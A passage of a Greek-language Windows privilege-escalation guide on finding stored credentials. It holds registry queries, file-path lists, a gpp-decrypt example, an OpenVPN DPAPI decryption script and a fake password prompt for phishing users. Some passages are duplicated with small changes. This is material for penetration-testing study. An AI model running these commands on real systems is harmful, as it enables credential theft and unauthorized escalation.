Οι διαμορφώσεις διακομιστή Velociraptor, που συνήθως ονομάζονται `server.config.yaml`, μπορεί να περιέχουν το `CA.private_key` της εσωτερικής CA. Αν ένας χρήστης με λιγότερα προνόμια μπορεί να διαβάσει αυτό το κλειδί, ενδέχεται να μπορεί να δημιουργήσει ένα πιστοποιητικό πελάτη API. Το αν αυτό οδηγεί σε υψηλότερα προνόμια εξαρτάται από τους ρόλους χρηστών του διακομιστή, την προσβασιμότητα του API και την ταυτότητα με την οποία εκτελείται ο διακομιστής ή ο πράκτορας-στόχος. Μια διαμόρφωση πελάτη περιέχει διαφορετικά δεδομένα· η εύρεσή της δεν αποδεικνύει πρόσβαση στην CA του διακομιστή. Σε ορισμένες εγκαταστάσεις, το ιδιωτικό κλειδί της CA διατηρείται εκτός σύνδεσης, επομένως μια αναγνώσιμη διαμόρφωση διακομιστή μπορεί επίσης να μην περιέχει το κλειδί υπογραφής.

Σε διακομιστή Windows, εξετάστε τη λίστα ελέγχου πρόσβασης (ACL) της διαμόρφωσης **server** στον κατάλογο εγκατάστασής της και τυχόν προστατευμένα αντίγραφα ασφαλείας. Μια πιθανή θέση είναι η `%ProgramFiles%\VelociraptorServer\server.config.yaml`· χρησιμοποιήστε τη διαδρομή που έχει διαμορφωθεί για την υπηρεσία, αν διαφέρει. Επιβεβαιώστε ότι η τρέχουσα ταυτότητα μπορεί να διαβάσει το αρχείο και ότι το `CA.private_key` υπάρχει πράγματι. Αποφύγετε την εκτύπωση του ιδιωτικού κλειδιού σε αρχεία καταγραφής ή σε αποτελέσματα απαρίθμησης. Η ροή εργασίας `config api_client` του προμηθευτή χρησιμοποιεί το κλειδί CA για την έκδοση πιστοποιητικού πελάτη, αλλά απαιτείται επίσης ένας ενεργός ρόλος στην πλευρά του διακομιστή· η δημιουργία ή η αλλαγή ενός τέτοιου ρόλου μπορεί να απαιτεί δικαιώματα εγγραφής στο datastore ή επανεκκίνηση. Μια υπάρχουσα προνομιακή ταυτότητα διακομιστή μπορεί να προσφέρει διέξοδο ακόμη κι όταν δεν είναι διαθέσιμα αυτά τα δικαιώματα εγγραφής. Τα ερωτήματα API με δικαιώματα εκτέλεσης εκτελούνται στο σχετικό περιβάλλον διακομιστή ή agent, το οποίο μπορεί να έχει υψηλά προνόμια.

Προστατεύστε τη διαμόρφωση του διακομιστή και τα αντίγραφα ασφαλείας με αυστηρούς ACL, διατηρήστε το κλειδί υπογραφής CA εκτός σύνδεσης όπου είναι δυνατό και περιορίστε τους ρόλους API και την πρόσβαση στους ακροατές. Δείτε την [τεκμηρίωση API του Velociraptor](https://docs.velociraptor.app/docs/server_automation/server_api/) και τις [οδηγίες διαμόρφωσης ασφαλείας](https://docs.velociraptor.app/docs/deployment/security/).

### <span class="translation-source-anchor" id="putty-creds"></span>Διαπιστευτήρια Putty

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Το Solar-PuTTY είναι ξεχωριστός διαχειριστής περιόδων σύνδεσης. Ο εγγενής κρυπτογραφημένος χώρος αποθήκευσής του μπορεί να βρίσκεται στη διεύθυνση `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat`, ενώ ένα εξαγόμενο αντίγραφο ασφαλείας περιόδων σύνδεσης μπορεί να ονομάζεται `sessions-backup.dat` και να αποθηκεύεται αλλού. Ο [οδηγός εξαγωγής της SolarWinds](https://thwack.solarwinds.com/discussion/comment/115591) αναφέρει ότι οι εξαγωγές κρυπτογραφούνται με κωδικό πρόσβασης και μπορεί να περιέχουν περιόδους σύνδεσης, κλειδιά, σενάρια, ετικέτες και συσχετίσεις· το [φόρουμ υποστήριξης](https://thwack.solarwinds.com/discussion/4520/saved-session-lost) της εντοπίζει τον εγγενή χώρο αποθήκευσης. Ελέγξτε πρώτα τα δικαιώματα αρχείων και τις διαδρομές. Η εύρεση οποιουδήποτε από τα δύο αρχεία δεν αποκαλύπτει τον κωδικό πρόσβασής του ούτε αποδεικνύει ότι κάποιο αποθηκευμένο διαπιστευτήριο παραμένει έγκυρο ή παρέχει υψηλότερα προνόμια.

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>Κλειδιά κεντρικών υπολογιστών SSH του Putty

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>Κλειδιά SSH στο μητρώο

Τα ιδιωτικά κλειδιά SSH μπορούν να αποθηκεύονται μέσα στο κλειδί μητρώου `HKCU\Software\OpenSSH\Agent\Keys`, επομένως θα πρέπει να ελέγξετε αν υπάρχει κάτι ενδιαφέρον εκεί:

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

Αν βρείτε κάποια καταχώριση σε αυτήν τη διαδρομή, πιθανότατα πρόκειται για αποθηκευμένο κλειδί SSH. Αποθηκεύεται κρυπτογραφημένο, αλλά μπορεί να αποκρυπτογραφηθεί εύκολα με το [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract).\
Περισσότερες πληροφορίες για αυτήν την τεχνική εδώ: [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

Αν η υπηρεσία `ssh-agent` δεν εκτελείται και θέλετε να ξεκινά αυτόματα κατά την εκκίνηση, εκτελέστε:

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> Φαίνεται ότι αυτή η τεχνική δεν ισχύει πλέον. Δοκίμασα να δημιουργήσω μερικά κλειδιά SSH, να τα προσθέσω με το `ssh-add` και να συνδεθώ μέσω SSH σε ένα μηχάνημα. Το μητρώο HKCU\Software\OpenSSH\Agent\Keys δεν υπάρχει και το procmon δεν εντόπισε χρήση του `dpapi.dll` κατά τον έλεγχο ταυτότητας με ασύμμετρο κλειδί.

### <span class="translation-source-anchor" id="unattended-files"></span>Αρχεία unattended

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

Μπορείτε επίσης να αναζητήσετε αυτά τα αρχεία χρησιμοποιώντας το **metasploit**: _post/windows/gather/enum_unattend_

Παράδειγμα περιεχομένου:

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>Αντίγραφα ασφαλείας SAM και SYSTEM

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

Τα αναγνώσιμα αρχεία αντιγράφων ασφαλείας Windows Imaging (`.wim`) μπορεί επίσης να περιέχουν τις offline κυψέλες `SAM`, `SECURITY` και `SYSTEM`. Δώστε προτεραιότητα στους τοπικά προσβάσιμους καταλόγους αντιγράφων ασφαλείας ή εικόνων και ελέγξτε τα **ονόματα των μελών** μιας εικόνας πριν εξαγάγετε οτιδήποτε· ένα όνομα αρχείου `.wim` από μόνο του δεν αποδεικνύει ότι εκτίθενται κυψέλες, ενώ οι συνηθισμένες εικόνες `install.wim`, `boot.wim` και αποκατάστασης είναι συχνά παραπλανητικές ενδείξεις. Ένα κοινόχρηστο στοιχείο SMB αποτελεί ξεχωριστή διαδρομή πρόσβασης και πρέπει να ελέγχεται μόνο όταν εμπίπτει στο πεδίο εφαρμογής του ελέγχου. Δείτε τις [οδηγίες της Microsoft για εικόνες των Windows](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images) και την [αναφορά αρχείων κυψελών μητρώου](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives).

### <span class="translation-source-anchor" id="cloud-credentials"></span>Διαπιστευτήρια cloud

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### <span class="translation-source-anchor" id="mcafee-sitelistxml"></span>SiteList.xml της McAfee

Αναζητήστε ένα αρχείο με όνομα **SiteList.xml**

### <span class="translation-source-anchor" id="cached-gpp-password"></span>Αποθηκευμένος κωδικός πρόσβασης GPP

Παλαιότερα υπήρχε μια δυνατότητα που επέτρεπε την ανάπτυξη προσαρμοσμένων τοπικών λογαριασμών διαχειριστή σε μια ομάδα μηχανημάτων μέσω των Προτιμήσεων πολιτικής ομάδας (GPP). Ωστόσο, αυτή η μέθοδος είχε σημαντικά κενά ασφαλείας. Πρώτον, τα Αντικείμενα πολιτικής ομάδας (GPO), που αποθηκεύονταν ως αρχεία XML στο SYSVOL, ήταν προσβάσιμα σε οποιονδήποτε χρήστη του τομέα. Δεύτερον, οι κωδικοί πρόσβασης σε αυτά τα GPP, οι οποίοι ήταν κρυπτογραφημένοι με AES256 χρησιμοποιώντας ένα δημόσια τεκμηριωμένο προεπιλεγμένο κλειδί, μπορούσαν να αποκρυπτογραφηθούν από οποιονδήποτε πιστοποιημένο χρήστη. Αυτό αποτελούσε σοβαρό κίνδυνο, καθώς μπορούσε να επιτρέψει στους χρήστες να αποκτήσουν αυξημένα δικαιώματα.

Για τον μετριασμό αυτού του κινδύνου, αναπτύχθηκε μια λειτουργία που αναζητά τοπικά αποθηκευμένα αρχεία GPP τα οποία περιέχουν ένα μη κενό πεδίο "cpassword". Μόλις εντοπίσει ένα τέτοιο αρχείο, η λειτουργία αποκρυπτογραφεί τον κωδικό πρόσβασης και επιστρέφει ένα προσαρμοσμένο αντικείμενο PowerShell. Αυτό το αντικείμενο περιλαμβάνει λεπτομέρειες για το GPP και τη θέση του αρχείου, διευκολύνοντας τον εντοπισμό και την αποκατάσταση αυτής της ευπάθειας ασφαλείας.

Αναζητήστε αυτά τα αρχεία στο `C:\ProgramData\Microsoft\Group Policy\history` ή στο _**C:\Documents και Settings\All Users\Application Data\Microsoft\Group Policy\history** (πριν από τα Windows Vista)_ :

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**Για να αποκρυπτογραφήσετε το cPassword:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

Χρησιμοποιήστε το crackmapexec για να βρείτε τους κωδικούς πρόσβασης:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>Διαμόρφωση Web του IIS

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

Παράδειγμα αρχείου web.config με διαπιστευτήρια:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>Αντίγραφα ασφαλείας στον ριζικό κατάλογο ιστού του IIS

Ένα παλιό αντίγραφο ασφαλείας ZIP που βρίσκεται απευθείας σε έναν ριζικό κατάλογο ιστού που εξυπηρετείται μπορεί να εκθέσει παλαιότερα αρχεία διαμόρφωσης και επαναχρησιμοποιήσιμα διαπιστευτήρια. Ελέγξτε τη διαμορφωμένη φυσική διαδρομή του ιστότοπου και αν το αρχείο είναι πράγματι προσβάσιμο μέσω HTTP, προτού το θεωρήσετε έκθεση. Η προεπιλεγμένη διαδρομή `C:\inetpub\wwwroot` είναι απλώς μια πιθανή θέση. Μια γρήγορη τοπική καταγραφή μπορεί να εμφανίσει ονόματα και μεγέθη χωρίς να ανοίξει τα αρχεία:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

Το όνομα ενός αρχείου αρχειοθήκης δεν αποδεικνύει ότι αυτό περιέχει κάποιο μυστικό ή ότι ένα διαπιστευτήριο που ανακτήθηκε παρέχει αυξημένα δικαιώματα.

### <span class="translation-source-anchor" id="openvpn-credentials"></span>Διαπιστευτήρια OpenVPN

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>Αρχεία καταγραφής

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>Ζητήστε διαπιστευτήρια

Μπορείτε πάντα να **ζητήσετε από τον χρήστη να εισαγάγει τα δικά του διαπιστευτήρια ή ακόμη και τα διαπιστευτήρια κάποιου άλλου χρήστη** , αν πιστεύετε ότι μπορεί να τα γνωρίζει (σημειώστε ότι το να **ζητήσετε** απευθείας από τον πελάτη τα **διαπιστευτήρια** είναι πραγματικά **επικίνδυνο**):

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**Πιθανά ονόματα αρχείων που περιέχουν διαπιστευτήρια**

Γνωστά αρχεία που παλαιότερα περιείχαν **κωδικούς πρόσβασης** σε **απλό κείμενο** ή **Base64**

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Παραλλαγή της λίστας ονομάτων αρχείων χωρίς την επέκταση του Password Safe

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Οι βάσεις δεδομένων Password Safe v3 χρησιμοποιούν συνήθως την επέκταση `.psafe3`. Αντιμετωπίστε ένα αντίστοιχο όνομα αρχείου ως πιθανό κρυπτογραφημένο θησαυροφυλάκιο· η παρουσία του δεν αποδεικνύει ότι μπορείτε να το διαβάσετε, να το ξεκλειδώσετε ή να χρησιμοποιήσετε τυχόν αποθηκευμένα διαπιστευτήρια. Κατά τον έλεγχο των θέσεων αποθήκευσης τέτοιων αρχείων, εξετάστε τα προσβάσιμα προφίλ χρηστών και τις διαμορφωμένες ρίζες κοινόχρηστων αρχείων.

Ένα αναγνώσιμο αρχείο KeePass `.kdbx` αποτελεί επίσης απλώς ένδειξη ύπαρξης κρυπτογραφημένου θησαυροφυλακίου. Για να το ξεκλειδώσετε απαιτείται ο πραγματικός κύριος κωδικός πρόσβασης, καθώς και τυχόν διαμορφωμένο αρχείο κλειδιού ή παράγοντες λογαριασμού. Αν ένας εξουσιοδοτημένος έλεγχος εντοπίσει σε κάποια καταχώριση ένα ζεύγος κατακερματισμών LM:NT, επαληθεύστε τον αναφερόμενο λογαριασμό και αν ο κατακερματισμός NT είναι τρέχων και γίνεται αποδεκτός από την υπηρεσία NTLM του προορισμού προτού εξετάσετε τη μέθοδο [pass-the-hash](../ntlm/README.md#pass-the-hash). Μια καταχώριση σε θησαυροφυλάκιο δεν παρέχει από μόνη της δικαιώματα διαχειριστή ή SYSTEM· πρέπει επίσης να ισχύουν η πρόσβαση σε απομακρυσμένες υπηρεσίες, τα δικαιώματα του λογαριασμού και τυχόν ξεχωριστό βήμα εκτέλεσης υπηρεσίας. Η απογραφή θα πρέπει να αναφέρει τη διαδρομή και την αναγνωσιμότητα του θησαυροφυλακίου, όχι να εκτυπώνει τη βάση δεδομένων ή τα αποθηκευμένα διαπιστευτήρια.

Αναζητήστε όλα τα προτεινόμενα αρχεία:

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Παραλλαγή της εντολής αναζήτησης χωρίς την επέκταση του Password Safe

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>Διαπιστευτήρια στον Κάδο Ανακύκλωσης

Θα πρέπει επίσης να ελέγξετε τον Κάδο Ανακύκλωσης για διαπιστευτήρια

Ελέγξτε τις προσβάσιμες καταχωρίσεις του Κάδου Ανακύκλωσης για διαγραμμένα αντίγραφα ασφαλείας και αρχεία αρχειοθέτησης ρυθμίσεων, καθώς και για αρχεία των οποίων τα ονόματα αναφέρουν ρητά διαπιστευτήρια. Ένα χρήσιμο αντίγραφο ασφαλείας `.7z`, `.zip` ή `.rar` μπορεί να είναι μηνών και να έχει ένα συνηθισμένο όνομα αρχείου. Τα Windows αποθηκεύουν την αρχική διαδρομή και τον χρόνο διαγραφής σε μια εγγραφή `$I` και το διαγραμμένο αρχείο ως αντίστοιχη καταχώριση `$R`· εξετάστε τα μεταδεδομένα και ελέγξτε αν η τρέχουσα ταυτότητα έχει δικαίωμα ανάγνωσης πριν ανοίξετε ένα αρχείο αρχειοθέτησης. Η ορατότητα εξαρτάται από τον τόμο, το SID χρήστη και τα δικαιώματα αρχείων, επομένως μια κενή λίστα δεν αποδεικνύει ότι δεν υπάρχει ανακτήσιμο αντίγραφο ασφαλείας. Αντιμετωπίστε το όνομα ενός αρχείου αρχειοθέτησης ως υποψήφιο για έλεγχο, όχι ως απόδειξη ότι περιέχει έγκυρο μυστικό.

Ένα προσβάσιμο διαγραμμένο αρχείο `.pfx` μπορεί επίσης να αποτελεί ένδειξη για **υπογραφή κώδικα** . Αν περιέχει προσβάσιμο ιδιωτικό κλειδί, αυτό μπορεί να υπογράψει ένα τροποποιημένο σενάριο PowerShell· [το PowerShell απαιτεί πιστοποιητικό υπογραφής κώδικα με ιδιωτικό κλειδί](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), και [οι κανόνες εκδότη του AppLocker αξιολογούν την ταυτότητα του υπογράφοντος και το πεδίο εφαρμογής του κανόνα](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). Η εκτέλεση μεταξύ λογαριασμών απαιτεί η τρέχουσα ταυτότητα να μπορεί να τροποποιήσει το συγκεκριμένο σενάριο, να υπάρχει ενεργός κανόνας που αποδέχεται την προκύπτουσα υπογραφή για το σενάριο και τον λογαριασμό-στόχο, καθώς και μια προγραμματισμένη εργασία ή άλλος καταναλωτής με υψηλότερα προνόμια που πράγματι το εκτελεί. Ένα όνομα αρχείου `.pfx`, ένα θέμα πιστοποιητικού ή ένα εγγράψιμο σενάριο από μόνο του δεν τεκμηριώνει αυτήν την αλυσίδα. Ελέγξτε τα μεταδεδομένα, τις ACL, την πολιτική και την προγραμματισμένη εντολή πριν ανοίξετε υλικό ιδιωτικού κλειδιού ή ενεργοποιήσετε την εργασία.

Ελέγξτε επίσης τις προσβάσιμες βάσεις δεδομένων προφίλ προγραμμάτων-πελατών ανταλλαγής μηνυμάτων, τις σημειώσεις και τα ληφθέντα αρχεία για στοιχεία σχετικά με διαπιστευτήρια. Ένα εξαγόμενο αντίγραφο ανάκτησης BitLocker μπορεί να είναι αποθηκευμένο ως HTML ή TXT, μερικές φορές μέσα σε ένα επώνυμο αρχείο αρχειοθέτησης αντιγράφων ασφαλείας. Αυτό το υλικό μπορεί να παρέχει πρόσβαση σε ξεχωριστό κρυπτογραφημένο τόμο δεδομένων που περιέχει παλαιότερα αντίγραφα ασφαλείας· εξετάστε τον τόμο και το αρχείο αρχειοθέτησης μόνο εφόσον έχετε εξουσιοδότηση πρόσβασης. Αν ένα αντίγραφο ασφαλείας περιλαμβάνει `NTDS.dit`, για την ανάκτηση διαπιστευτηρίων τομέα εκτός σύνδεσης απαιτείται επίσης η αντίστοιχη ομάδα μητρώου `SYSTEM`, όπως περιγράφεται στη [ροή εργασιών για αντίγραφα ασφαλείας και προνομιούχες ομάδες](../active-directory-methodology/privileged-groups-and-token-privileges.md). Τα ονόματα αρχείων και ένας κλειδωμένος τόμος από μόνα τους δεν αποδεικνύουν ότι υπάρχει χρησιμοποιήσιμο κλειδί ανάκτησης ή αντίγραφο ασφαλείας τομέα.

Για να **ανακτήσετε κωδικούς πρόσβασης** που έχουν αποθηκευτεί από διάφορα προγράμματα, μπορείτε να χρησιμοποιήσετε: [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>Μέσα στο μητρώο

**Άλλα πιθανά κλειδιά μητρώου με διαπιστευτήρια**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**Εξαγωγή κλειδιών OpenSSH από το μητρώο.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>Ιστορικό προγραμμάτων περιήγησης

Θα πρέπει να ελέγξετε για βάσεις δεδομένων όπου αποθηκεύονται κωδικοί πρόσβασης από το **Chrome ή το Firefox** .\
Θα πρέπει να ελέγξετε για βάσεις δεδομένων όπου αποθηκεύονται κωδικοί πρόσβασης από το **Chrome, το Edge ή το Firefox** .\
Ελέγξτε επίσης το ιστορικό, τους σελιδοδείκτες και τα αγαπημένα των προγραμμάτων περιήγησης, καθώς ενδέχεται να είναι αποθηκευμένοι εκεί κάποιοι **κωδικοί πρόσβασης** .

